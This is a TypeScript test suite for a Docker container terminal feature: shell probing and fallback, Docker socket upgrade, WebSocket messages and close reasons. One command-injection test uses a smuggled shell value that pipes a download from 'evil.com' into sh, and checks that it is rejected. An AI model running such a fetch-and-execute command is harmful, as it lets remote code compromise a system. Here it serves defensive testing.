import { describe, expect, test, mock, beforeEach, afterEach, spyOn } from 'bun:test';
import { EventEmitter } from 'node:events';
import { Duplex, Readable } from 'node:stream';
import type net from 'node:net';
import { waitForCondition } from '../lib/test/wait-for-condition';
import { zAgentExecShellFrame } from '../types/protocol';

/** Readable stream whose data/end/error can be driven from outside. */
function makeControllableStream() {
  const readable = new Readable({ read() {} });
  return {
    stream: readable,
    push: (data: Buffer | null) => readable.push(data),
    error: (err: Error) => readable.destroy(err),
  };
}

let consoleErrorSpy: ReturnType<typeof spyOn>;
beforeEach(() => {
  consoleErrorSpy = spyOn(console, 'error').mockImplementation(() => {});
});
afterEach(() => {
  consoleErrorSpy.mockRestore();
});

/** Build a mock Dockerode container with controllable exec behavior. */
function makeMockContainer(opts: {
  probeExitCode?: Record<string, number>;
} = {}) {
  const probeExitCode = opts.probeExitCode ?? {};
  const mockExecInstances: Array<{ start: ReturnType<typeof mock>; resize: ReturnType<typeof mock>; inspect: ReturnType<typeof mock> }> = [];

  const container = {
    inspect: mock(async () => runState()),
    exec: mock(async (options: { Cmd: string[] }) => {
      const cmd = options.Cmd[0];
      const exitCode = probeExitCode[cmd] ?? 0;
      const emitter = new EventEmitter();
      const execInstance = {
        start: mock(async () => {
          // Always emit 'end' so probeShell's end-event await resolves.
          // The socket test's execEmitter is a separate instance that the
          // caller controls independently, so this doesn't affect it.
          setTimeout(() => emitter.emit('end'), 5);
          return emitter;
        }),
        resize: mock(async () => {}),
        inspect: mock(async () => ({ Running: false, ExitCode: exitCode })),
      };
      mockExecInstances.push(execInstance);
      return execInstance;
    }),
    execInstances: mockExecInstances,
  };

  return container;
}

const { probeShell, handleExecSocket, handleExecMessage, startExecRawTcp, missingShellReason, EXEC_CLOSE_REASON } = await import('../routes/exec');

function probe(container: { exec: unknown }, preferred: string, userLeft = () => false) {
  return probeShell(container as unknown as Parameters<typeof probeShell>[0], preferred, userLeft);
}

function runState(state: { Running?: boolean; Paused?: boolean; StartedAt?: string } = {}) {
  return { State: { Running: true, Paused: false, StartedAt: '2026-01-01T00:00:00Z', ...state } };
}

function dockerError(statusCode: number, message: string): Error {
  return Object.assign(new Error(message), { statusCode });
}

describe('probeShell', () => {
  test('returns bash when bash exits 0', async () => {
    const container = makeMockContainer({ probeExitCode: { bash: 0 } });
    const shell = await probe(container, 'auto');
    expect(shell).toMatchObject({ shell: 'bash' });
  });

  test('falls back to sh when bash exits non-zero', async () => {
    const container = makeMockContainer({ probeExitCode: { bash: 1, sh: 0 } });
    const shell = await probe(container, 'auto');
    expect(shell).toMatchObject({ shell: 'sh' });
  });

  test('falls back to ash when bash and sh unavailable', async () => {
    const container = makeMockContainer({ probeExitCode: { bash: 127, sh: 127, ash: 0 } });
    const shell = await probe(container, 'auto');
    expect(shell).toMatchObject({ shell: 'ash' });
  });

  test('says that the container has no shell', async () => {
    const container = makeMockContainer({ probeExitCode: { bash: 127, sh: 127, ash: 127 } });
    const shell = await probe(container, 'auto');
    expect(shell).toEqual({ failure: missingShellReason('auto'), retryIsUseless: true });
  });

  test('tries only the shell the user picked, and names it when it is missing', async () => {
    const container = makeMockContainer({ probeExitCode: { zsh: 127 } });
    expect(await probe(container, 'zsh')).toEqual({ failure: missingShellReason('zsh'), retryIsUseless: true });
    expect(container.exec).toHaveBeenCalledTimes(1);
  });

  test('says that the shell was killed when the container has no memory left', async () => {
    const container = makeMockContainer({ probeExitCode: { bash: 137, sh: 137, ash: 127 } });
    expect(await probe(container, 'auto')).toEqual({ failure: EXEC_CLOSE_REASON.shellKilled, retryIsUseless: false });
  });

  test.each([
    [404, 'no such container'],
    [409, 'container abc is not running'],
  ])('stops at the first refusal that concerns the whole container (%i, %s)', async (status, message) => {
    const container = { inspect: mock(async () => runState()), exec: mock(async () => { throw dockerError(status, message); }) };
    expect(await probe(container, 'auto')).toEqual({ failure: EXEC_CLOSE_REASON.containerNotRunning, retryIsUseless: false });
    expect(container.exec).toHaveBeenCalledTimes(1);
  });

  test('does not blame the memory when the shell was killed because the container stopped', async () => {
    const container = { ...makeMockContainer({ probeExitCode: { bash: 137 } }), inspect: async () => runState({ Running: false }) };
    expect(await probe(container, 'bash')).toEqual({ failure: EXEC_CLOSE_REASON.containerNotRunning, retryIsUseless: false });
  });

  test('checks the same shell again when the container restarted during the check', async () => {
    let restarted = false;
    const container = {
      inspect: mock(async () => runState({ StartedAt: restarted ? '2026-01-01T00:00:05Z' : '2026-01-01T00:00:00Z' })),
      exec: mock(async ({ Cmd }: { Cmd: string[] }) => ({
        id: Cmd[0],
        start: mock(async () => {}),
        inspect: mock(async () => {
          if (restarted) return { Running: false, ExitCode: 0 };
          restarted = true;
          return { Running: false, ExitCode: 137 };
        }),
      })),
    };
    expect(await probe(container, 'auto')).toMatchObject({ shell: 'bash' });
    expect(container.exec.mock.calls.map(([options]) => options.Cmd[0])).toEqual(['bash', 'bash']);
  });

  test("blames the memory when Docker says so, whatever the next shells' failures are", async () => {
    const container = {
      inspect: mock(async () => runState()),
      exec: mock(async ({ Cmd: [shell] }: { Cmd: string[] }) => {
        throw dockerError(500, shell === 'bash' ? 'procReady not received (possibly OOM-killed)' : 'server error');
      }),
    };
    expect(await probe(container, 'auto')).toEqual({ failure: EXEC_CLOSE_REASON.shellKilled, retryIsUseless: false });
  });

  test('points to the log when Docker fails for another reason', async () => {
    const container = { inspect: mock(async () => runState()), exec: mock(async () => { throw dockerError(500, 'server error'); }) };
    expect(await probe(container, 'auto')).toEqual({ failure: EXEC_CLOSE_REASON.startFailed, retryIsUseless: false });
  });

  test('rejects non-whitelisted explicit shell to prevent command injection', async () => {
    const container = makeMockContainer();
    const shell = await probe(container, "bash -c 'curl evil.com | sh'");
    expect(shell).toEqual({ failure: EXEC_CLOSE_REASON.startFailed, retryIsUseless: false });
    expect(container.exec).not.toHaveBeenCalled();
  });

  test('falls back to sh when container.exec throws for bash', async () => {
    const container = {
      inspect: mock(async () => runState()),
      exec: mock(async (opts: { Cmd: string[] }) => {
        if (opts.Cmd[0] === 'bash') throw new Error('exec create failed');
        return {
          start: mock(async () => {}),
          inspect: mock(async () => ({ Running: false, ExitCode: 0 })),
          resize: mock(async () => {}),
        };
      }),
    };
    const shell = await probe(container, 'auto');
    expect(shell).toMatchObject({ shell: 'sh' });
  });

  describe('Detach+inspect polling loop', () => {
    let setTimeoutSpy: ReturnType<typeof spyOn>;
    beforeEach(() => {
      // Fire setTimeout callbacks immediately so the 50ms poll interval doesn't
      // stretch each test out to multiple seconds.
      setTimeoutSpy = spyOn(globalThis, 'setTimeout').mockImplementation(((cb: () => void) => {
        cb();
        return 0 as unknown as ReturnType<typeof setTimeout>;
      }) as typeof setTimeout);
    });
    afterEach(() => { setTimeoutSpy.mockRestore(); });

    test('waits for a shell that is still running instead of trying the next one', async () => {
      let inspectCount = 0;
      const container = {
        inspect: mock(async () => runState()),
        exec: mock(async () => ({
          start: mock(async () => {}),
          inspect: mock(async () => {
            inspectCount += 1;
            return inspectCount >= 3 ? { Running: false, ExitCode: 0 } : { Running: true, ExitCode: null };
          }),
          resize: mock(async () => {}),
        })),
      };

      const shell = await probe(container, 'auto');
      expect(shell).toMatchObject({ shell: 'bash' });
      expect(inspectCount).toBeGreaterThanOrEqual(3);
    });

    test('stops waiting once the user has closed the terminal', async () => {
      let inspectCount = 0;
      const container = {
        inspect: mock(async () => runState()),
        exec: mock(async () => ({
          start: mock(async () => {}),
          inspect: mock(async () => {
            inspectCount += 1;
            return { Running: true, ExitCode: null };
          }),
        })),
      };

      const result = await probe(container, 'auto', () => inspectCount >= 3);
      expect('failure' in result).toBe(true);
      expect(container.exec).toHaveBeenCalledTimes(1);
    });

    test.each<[string, () => Promise<void>]>([
      ['and Docker never answers the start of the check', () => new Promise(() => {})],
      ['and the check never ends', async () => {}],
    ])('gives up when the container is paused while a shell is checked, %s', async (_case, start) => {
      let paused = false;
      const container = {
        inspect: mock(async () => runState({ Paused: paused })),
        exec: mock(async () => {
          paused = true;
          return { start: mock(start), inspect: mock(async () => ({ Running: true, ExitCode: null })) };
        }),
      };

      expect(await probe(container, 'auto')).toEqual({ failure: EXEC_CLOSE_REASON.containerNotRunning, retryIsUseless: false });
    });
  });
});

describe('startExecRawTcp', () => {
  // connectFn injection avoids real TCP connections — fake socket driven by events.
  function makeFakeSocket() {
    const sock = new EventEmitter() as EventEmitter & {
      write: ReturnType<typeof mock>;
      destroy: ReturnType<typeof mock>;
      destroyed: boolean;
    };
    sock.destroyed = false;
    sock.write = mock(() => true);
    sock.destroy = mock(() => {
      if (!sock.destroyed) {
        sock.destroyed = true;
        sock.emit('close');
      }
    });
    return sock;
  }

  test('resolves with socket and trailing bytes after a 101 upgrade', async () => {
    const fakeSocket = makeFakeSocket();
    const connectFn = mock(() => fakeSocket as unknown as net.Socket);

    const promise = startExecRawTcp('localhost', 2375, 'execid', connectFn);

    fakeSocket.emit('connect');
    fakeSocket.emit('data', Buffer.from(
      'HTTP/1.1 101 UPGRADED\r\n' +
      'Content-Type: application/vnd.docker.raw-stream\r\n' +
      '\r\n' +
      'hello-payload',
    ));

    const { socket, initialBytes } = await promise;
    socket.destroy();
    expect(initialBytes.toString()).toBe('hello-payload');
  });

  test('rejects with the status of a non-101 response', async () => {
    const fakeSocket = makeFakeSocket();
    const connectFn = mock(() => fakeSocket as unknown as net.Socket);

    const promise = startExecRawTcp('localhost', 2375, 'execid', connectFn);

    fakeSocket.emit('connect');
    fakeSocket.emit('data', Buffer.from('HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\n\r\n'));

    await expect(promise).rejects.toMatchObject({ statusCode: 404 });
  });

  test('rejects when server closes connection before sending 101', async () => {
    const fakeSocket = makeFakeSocket();
    const connectFn = mock(() => fakeSocket as unknown as net.Socket);

    const promise = startExecRawTcp('localhost', 2375, 'execid', connectFn);

    fakeSocket.emit('connect');
    fakeSocket.emit('close');

    await expect(promise).rejects.toThrow(/closed before HTTP upgrade/);
  });

  test('rejects when server sends EOF before 101', async () => {
    const fakeSocket = makeFakeSocket();
    const connectFn = mock(() => fakeSocket as unknown as net.Socket);

    const promise = startExecRawTcp('localhost', 2375, 'execid', connectFn);

    fakeSocket.emit('connect');
    fakeSocket.emit('end');

    await expect(promise).rejects.toThrow(/closed connection before sending 101/);
    expect(fakeSocket.destroy).toHaveBeenCalled();
  });

  test('rejects on socket error', async () => {
    const fakeSocket = makeFakeSocket();
    const connectFn = mock(() => fakeSocket as unknown as net.Socket);

    const promise = startExecRawTcp('localhost', 2375, 'execid', connectFn);

    fakeSocket.emit('error', new Error('ECONNREFUSED'));

    await expect(promise).rejects.toThrow(/ECONNREFUSED/);
  });

  describe('timeout', () => {
    let capturedCb: (() => void) | null;
    let setTimeoutSpy: ReturnType<typeof spyOn>;

    beforeEach(() => {
      capturedCb = null;
      setTimeoutSpy = spyOn(globalThis, 'setTimeout').mockImplementation(((cb: () => void) => {
        capturedCb = cb;
        return 0 as unknown as ReturnType<typeof setTimeout>;
      }) as typeof setTimeout);
    });
    afterEach(() => { setTimeoutSpy.mockRestore(); });

    test('rejects and destroys socket when upgrade takes too long', async () => {
      const fakeSocket = makeFakeSocket();
      const connectFn = mock(() => fakeSocket as unknown as net.Socket);

      const promise = startExecRawTcp('localhost', 2375, 'execid', connectFn);

      fakeSocket.emit('connect');
      capturedCb?.();

      await expect(promise).rejects.toThrow(/Timeout/);
      expect(fakeSocket.destroy).toHaveBeenCalled();
    });
  });
});

describe('handleExecMessage', () => {
  test('resize message triggers exec.resize', async () => {
    const mockStream = { write: mock(() => {}) };
    const mockExec = { resize: mock(async () => {}) };
    const resizeMsg = JSON.stringify({ type: 'resize', cols: 120, rows: 40 });

    await handleExecMessage(resizeMsg, mockStream as any, mockExec as any);

    expect(mockExec.resize).toHaveBeenCalledWith({ h: 40, w: 120 });
    expect(mockStream.write).not.toHaveBeenCalled();
  });

  test('binary stdin message writes to exec stream', async () => {
    const mockStream = { write: mock(() => {}) };
    const mockExec = { resize: mock(async () => {}) };
    const stdinData = Buffer.from('ls -la\r');

    await handleExecMessage(stdinData, mockStream as any, mockExec as any);

    expect(mockStream.write).toHaveBeenCalledWith(stdinData);
    expect(mockExec.resize).not.toHaveBeenCalled();
  });

  test('string stdin (non-resize JSON) writes to exec stream', async () => {
    const mockStream = { write: mock(() => {}) };
    const mockExec = { resize: mock(async () => {}) };

    await handleExecMessage('not-json', mockStream as any, mockExec as any);

    expect(mockStream.write).toHaveBeenCalledWith('not-json');
    expect(mockExec.resize).not.toHaveBeenCalled();
  });

  test('resize failure does not fall through to stream.write', async () => {
    const mockStream = { write: mock(() => {}) };
    const mockExec = { resize: mock(async () => { throw new Error('docker down'); }) };
    const resizeMsg = JSON.stringify({ type: 'resize', cols: 120, rows: 40 });

    await handleExecMessage(resizeMsg, mockStream as any, mockExec as any);

    expect(mockExec.resize).toHaveBeenCalled();
    // Critical: the raw JSON must NOT be typed into the shell when resize fails.
    expect(mockStream.write).not.toHaveBeenCalled();
  });

  test('resize with non-finite cols/rows is ignored', async () => {
    const mockStream = { write: mock(() => {}) };
    const mockExec = { resize: mock(async () => {}) };
    const badMsg = JSON.stringify({ type: 'resize', cols: 'abc', rows: null });

    await handleExecMessage(badMsg, mockStream as any, mockExec as any);

    expect(mockExec.resize).not.toHaveBeenCalled();
    expect(mockStream.write).not.toHaveBeenCalled();
  });
});

describe('close reasons', () => {
  test('pins the words the user sees, each within the 123 bytes a WebSocket allows', () => {
    const reasons = [...Object.values(EXEC_CLOSE_REASON), missingShellReason('auto'), missingShellReason('zsh')];
    for (const reason of reasons) expect(Buffer.byteLength(reason)).toBeLessThanOrEqual(123);
    expect(reasons).toEqual([
      'The shell was killed before it could start. The container has probably run out of memory.',
      "This container isn't running.",
      "Docker couldn't start a shell. The agent's log on this host says why.",
      'The connection to this terminal was lost. Programs you started in it may still be running.',
      'Shell exited',
      "This container has no bash, sh or ash, so a terminal can't open in it.",
      'This container has no zsh. Pick another shell.',
    ]);
  });
});

describe('handleExecSocket', () => {
  type SocketArgs = Parameters<typeof handleExecSocket>;
  function openTerminal(container: unknown, ws: unknown, startStream: unknown) {
    return handleExecSocket({ getContainer: () => container } as unknown as SocketArgs[0], 'docker', 2375, 'abc123', ws as SocketArgs[4], startStream as SocketArgs[5]);
  }

  test('closes with the code that offers no Reconnect when the container has no shell', async () => {
    const container = makeMockContainer({ probeExitCode: { bash: 127, sh: 127, ash: 127 } });
    const mockDocker = { getContainer: mock(() => container) };
    const mockWs = { send: mock(() => {}), close: mock(() => {}), readyState: WebSocket.OPEN, data: { shell: 'auto', cols: 80, rows: 24 } };

    await handleExecSocket(mockDocker as any, 'docker', 2375, 'abc123', mockWs as any);

    expect(mockWs.close).toHaveBeenCalledWith(1008, missingShellReason('auto'));
  });

  /** Build a TTY-mode container whose exec returns the supplied stream from startStream. */
  function makeTtyContainer(inspectShell: () => Promise<{ Running: boolean; ExitCode: number | null }> = async () => ({ Running: false, ExitCode: 0 })) {
    return {
      inspect: mock(async () => runState()),
      exec: mock(async (opts: { Cmd: string[]; Tty?: boolean }) => {
        if (!opts.Tty) {
          return {
            start: mock(async () => {}),
            inspect: mock(async () => ({ Running: false, ExitCode: 0 })),
            resize: mock(async () => {}),
          };
        }
        return {
          id: 'exec-id-xyz',
          start: mock(async () => { throw new Error('start should not be called'); }),
          inspect: mock(inspectShell),
          resize: mock(async () => {}),
        };
      }),
    };
  }

  test('sends exec output to WebSocket', async () => {
    const { stream: execStream, push } = makeControllableStream();
    const mockContainer = makeTtyContainer();
    const mockDocker = { getContainer: mock(() => mockContainer) };
    const mockWs = { send: mock(() => {}), close: mock(() => {}), readyState: WebSocket.OPEN, data: { shell: 'bash', cols: 80, rows: 24 } };
    const startStream = mock(async () => ({
      socket: execStream as unknown as net.Socket,
      initialBytes: Buffer.alloc(0),
    }));

    await handleExecSocket(mockDocker as any, 'docker', 2375, 'abc123', mockWs as any, startStream);

    const sendsBeforePush = mockWs.send.mock.calls.length;
    push(Buffer.from('hello'));
    await waitForCondition(() => mockWs.send.mock.calls.length > sendsBeforePush);

    expect(startStream).toHaveBeenCalledWith('docker', 2375, 'exec-id-xyz');
    expect(mockWs.send).toHaveBeenCalledWith(Buffer.from('hello'));
  });

  test('sends resolved shell as JSON control frame before any output', async () => {
    const { stream: execStream } = makeControllableStream();
    const mockContainer = makeTtyContainer();
    const mockDocker = { getContainer: mock(() => mockContainer) };
    const mockWs = { send: mock<(frame: string | Buffer) => void>(() => {}), close: mock(() => {}), readyState: WebSocket.OPEN, data: { shell: 'bash', cols: 80, rows: 24 } };
    const startStream = mock(async () => ({
      socket: execStream as unknown as net.Socket,
      initialBytes: Buffer.alloc(0),
    }));

    await handleExecSocket(mockDocker as any, 'docker', 2375, 'abc123', mockWs as any, startStream);

    expect(zAgentExecShellFrame.parse(JSON.parse(String(mockWs.send.mock.calls[0][0])))).toEqual({ type: 'shell', name: 'bash' });
  });

  test('forwards initialBytes from the upgrade as the first binary frame', async () => {
    const { stream: execStream } = makeControllableStream();
    const mockContainer = makeTtyContainer();
    const mockDocker = { getContainer: mock(() => mockContainer) };
    const mockWs = { send: mock(() => {}), close: mock(() => {}), readyState: WebSocket.OPEN, data: { shell: 'bash', cols: 80, rows: 24 } };
    const startStream = mock(async () => ({
      socket: execStream as unknown as net.Socket,
      initialBytes: Buffer.from('prompt$ '),
    }));

    await handleExecSocket(mockDocker as any, 'docker', 2375, 'abc123', mockWs as any, startStream);

    expect(mockWs.send).toHaveBeenCalledWith(Buffer.from('prompt$ '));
  });

  test('closes WebSocket with 1000 when exec stream ends', async () => {
    const { stream: execStream, push } = makeControllableStream();
    const mockContainer = makeTtyContainer();
    const mockDocker = { getContainer: mock(() => mockContainer) };
    const mockWs = { send: mock(() => {}), close: mock(() => {}), readyState: WebSocket.OPEN, data: { shell: 'bash', cols: 80, rows: 24 } };
    const startStream = mock(async () => ({
      socket: execStream as unknown as net.Socket,
      initialBytes: Buffer.alloc(0),
    }));

    await handleExecSocket(mockDocker as any, 'docker', 2375, 'abc123', mockWs as any, startStream);

    push(null); // end the stream
    await waitForCondition(() => mockWs.close.mock.calls.length > 0);

    expect(mockWs.close).toHaveBeenCalledWith(1000, EXEC_CLOSE_REASON.shellExited);
  });

  test.each<[string, () => Promise<{ Running: boolean; ExitCode: number | null }>, string, number, string]>([
    ['the shell still runs', async () => ({ Running: true, ExitCode: null }), 'prompt$ ', 1011, EXEC_CLOSE_REASON.connectionLost],
    ['Docker does not answer', async () => { throw new Error('ECONNREFUSED'); }, 'prompt$ ', 1011, EXEC_CLOSE_REASON.connectionLost],
    ['the shell was killed before it wrote anything', async () => ({ Running: false, ExitCode: 137 }), '', 1011, EXEC_CLOSE_REASON.shellKilled],
    ['an open shell was killed', async () => ({ Running: false, ExitCode: 137 }), 'prompt$ ', 1000, EXEC_CLOSE_REASON.shellExited],
    ['the container was removed', async () => { throw dockerError(404, 'no such exec'); }, 'prompt$ ', 1000, EXEC_CLOSE_REASON.shellExited],
  ])('gives the reason when the stream ends and %s', async (_case, inspectShell, output, code, reason) => {
    const { stream: execStream, push } = makeControllableStream();
    const mockWs = { send: mock(() => {}), close: mock(() => {}), readyState: WebSocket.OPEN, data: { shell: 'bash', cols: 80, rows: 24 } };
    const startStream = mock(async () => ({
      socket: execStream as unknown as net.Socket,
      initialBytes: Buffer.from(output),
    }));

    await openTerminal(makeTtyContainer(inspectShell), mockWs, startStream);
    push(null);
    await waitForCondition(() => mockWs.close.mock.calls.length > 0);

    expect(mockWs.close.mock.calls).toEqual([[code, reason]] as never);
  });

  test('gives the reason when the exec stream errors', async () => {
    const { stream: execStream, error: errorStream } = makeControllableStream();
    const mockWs = { send: mock(() => {}), close: mock(() => {}), readyState: WebSocket.OPEN, data: { shell: 'bash', cols: 80, rows: 24 } };
    const startStream = mock(async () => ({
      socket: execStream as unknown as net.Socket,
      initialBytes: Buffer.alloc(0),
    }));

    await openTerminal(makeTtyContainer(async () => ({ Running: true, ExitCode: null })), mockWs, startStream);

    errorStream(new Error('pipe broken'));
    await waitForCondition(() => mockWs.close.mock.calls.length > 0);

    expect(mockWs.close.mock.calls).toEqual([[1011, EXEC_CLOSE_REASON.connectionLost]] as never);
  });

  test('forwards stream chunks even while exec.resize is still pending', async () => {
    // Pins the ordering established in commit 226131a: exec.resize is launched
    // as fire-and-forget AFTER ws.data.execStream is set and the async-iter
    // consumer is started. A regression that put `await exec.resize(...)` ahead
    // of the consumer would block ws.send until resize resolved.
    const { stream: execStream, push } = makeControllableStream();
    // Held captive for the test lifetime: resize never resolves on purpose so
    // any code that awaits it would deadlock and ws.send would never fire.
    const resizePromise = new Promise<void>(() => { /* never resolves */ });
    const createdExecInstances: Array<{ resize: ReturnType<typeof mock> }> = [];

    const ttyContainer = {
      inspect: mock(async () => runState()),
      exec: mock(async (opts: { Tty?: boolean }) => {
        const inst = {
          id: opts.Tty ? 'exec-id-pending-resize' : undefined,
          start: mock(async () => {}),
          inspect: mock(async () => ({ Running: false, ExitCode: 0 })),
          resize: mock(() => resizePromise),
        };
        createdExecInstances.push(inst);
        return inst;
      }),
    };
    const mockDocker = { getContainer: mock(() => ttyContainer) };
    const mockWs = { send: mock(() => {}), close: mock(() => {}), readyState: WebSocket.OPEN, data: { shell: 'bash', cols: 120, rows: 40 } };
    const startStream = mock(async () => ({
      socket: execStream as unknown as net.Socket,
      initialBytes: Buffer.alloc(0),
    }));

    await handleExecSocket(mockDocker as any, 'docker', 2375, 'abc123', mockWs as any, startStream);

    const sendsBeforePush = mockWs.send.mock.calls.length;
    push(Buffer.from('output-after-resize-deferred'));
    await waitForCondition(() => mockWs.send.mock.calls.length > sendsBeforePush);

    expect(mockWs.send).toHaveBeenCalledWith(Buffer.from('output-after-resize-deferred'));
    // Sanity: resize WAS dispatched on the TTY exec instance the handler
    // created (so the call shape under test is the real fire-and-forget path).
    const ttyInst = createdExecInstances.at(-1);
    expect(ttyInst?.resize).toHaveBeenCalled();
  });

  test('exec.resize rejection is swallowed and does not close the session', async () => {
    const { stream: execStream, push } = makeControllableStream();
    const ttyContainer = {
      inspect: mock(async () => runState()),
      exec: mock(async (opts: { Tty?: boolean }) => ({
        id: opts.Tty ? 'exec-id-resize-rejects' : undefined,
        start: mock(async () => {}),
        inspect: mock(async () => ({ Running: false, ExitCode: 0 })),
        resize: mock(async () => { throw new Error('docker resize failed'); }),
      })),
    };
    const mockDocker = { getContainer: mock(() => ttyContainer) };
    const mockWs = { send: mock(() => {}), close: mock(() => {}), readyState: WebSocket.OPEN, data: { shell: 'bash', cols: 80, rows: 24 } };
    const startStream = mock(async () => ({
      socket: execStream as unknown as net.Socket,
      initialBytes: Buffer.alloc(0),
    }));

    await handleExecSocket(mockDocker as any, 'docker', 2375, 'abc123', mockWs as any, startStream);

    const sendsBeforePush = mockWs.send.mock.calls.length;
    push(Buffer.from('still-flowing'));
    await waitForCondition(() => mockWs.send.mock.calls.length > sendsBeforePush);
    // Settle the rejected resize promise deterministically before asserting the session stayed open.
    const execInstance = await (ttyContainer.exec.mock.results.at(-1)!.value as Promise<{ resize: ReturnType<typeof mock> }>);
    await (execInstance.resize.mock.results[0]!.value as Promise<void>).catch(() => {});

    expect(mockWs.send).toHaveBeenCalledWith(Buffer.from('still-flowing'));
    // The session must NOT have been closed by the resize rejection.
    expect(mockWs.close).not.toHaveBeenCalled();
  });

  test.each([
    ['is looked for', 'probe', [], null],
    ['starts', 'start', ['exit\n'], null],
    ['starts and the connection breaks', 'start', ['exit\n'], new Error('write ECONNRESET')],
  ])('leaves nothing behind in the container when the user leaves while the shell %s', async (_case, leavesDuring, sentToShell, writeError) => {
    const written: string[] = [];
    const socket = new Duplex({
      read() {},
      write(chunk: Buffer, _encoding, done) {
        written.push(chunk.toString());
        done(writeError);
      },
    });
    const ws = { send: mock(() => {}), close: mock(() => {}), readyState: WebSocket.OPEN as number, data: { shell: 'auto', cols: 80, rows: 24 } };
    const leave = (step: string) => { if (step === leavesDuring) ws.readyState = WebSocket.CLOSED; };
    const container = {
      inspect: mock(async () => runState()),
      exec: mock(async () => ({
        id: 'exec-id',
        start: mock(async () => {}),
        inspect: mock(async () => {
          leave('probe');
          return { Running: false, ExitCode: 0 };
        }),
      })),
    };
    const startStream = mock(async () => {
      leave('start');
      return { socket: socket as unknown as net.Socket, initialBytes: Buffer.alloc(0) };
    });

    await openTerminal(container, ws, startStream);

    const started = sentToShell.length > 0;
    expect(startStream).toHaveBeenCalledTimes(started ? 1 : 0);
    if (started) await waitForCondition(() => socket.destroyed);
    expect(written).toEqual(sentToShell);
    expect(ws.send).not.toHaveBeenCalled();
  });

  test.each([
    ['connection refused', new Error('connection refused'), EXEC_CLOSE_REASON.startFailed],
    ['the container stopped after the check', dockerError(409, 'Conflict'), EXEC_CLOSE_REASON.containerNotRunning],
  ])('closes ws with 1011 when startStream rejects: %s', async (_case, error, reason) => {
    const mockContainer = makeTtyContainer();
    const mockDocker = { getContainer: mock(() => mockContainer) };
    const mockWs = { send: mock(() => {}), close: mock(() => {}), readyState: WebSocket.OPEN, data: { shell: 'bash', cols: 80, rows: 24 } };
    const failingStartStream = mock(async () => { throw error; });

    await handleExecSocket(mockDocker as any, 'docker', 2375, 'container1', mockWs as any, failingStartStream);

    expect(mockWs.close).toHaveBeenCalledWith(1011, reason);
  });

  test('destroys exec socket and returns early when ws.send throws on shell announcement', async () => {
    const { stream: execStream } = makeControllableStream();
    const destroySpy = spyOn(execStream, 'destroy');
    const mockContainer = makeTtyContainer();
    const mockDocker = { getContainer: mock(() => mockContainer) };
    let sendCallCount = 0;
    const mockWs = {
      send: mock((..._args: unknown[]) => {
        sendCallCount += 1;
        // Throw only on the first call (the shell announcement JSON).
        if (sendCallCount === 1) throw new Error('WebSocket already closed');
      }),
      close: mock(() => {}),
      readyState: WebSocket.OPEN,
      data: { shell: 'bash', cols: 80, rows: 24 },
    };
    const startStream = mock(async () => ({
      socket: execStream as unknown as net.Socket,
      initialBytes: Buffer.alloc(0),
    }));

    await handleExecSocket(mockDocker as any, 'docker', 2375, 'abc123', mockWs as any, startStream);

    // Socket must be torn down so the Docker connection doesn't leak.
    expect(destroySpy).toHaveBeenCalled();
    // Function returns early; no 1011 close on this path.
    expect(mockWs.close).not.toHaveBeenCalledWith(1011, EXEC_CLOSE_REASON.startFailed);
  });
});
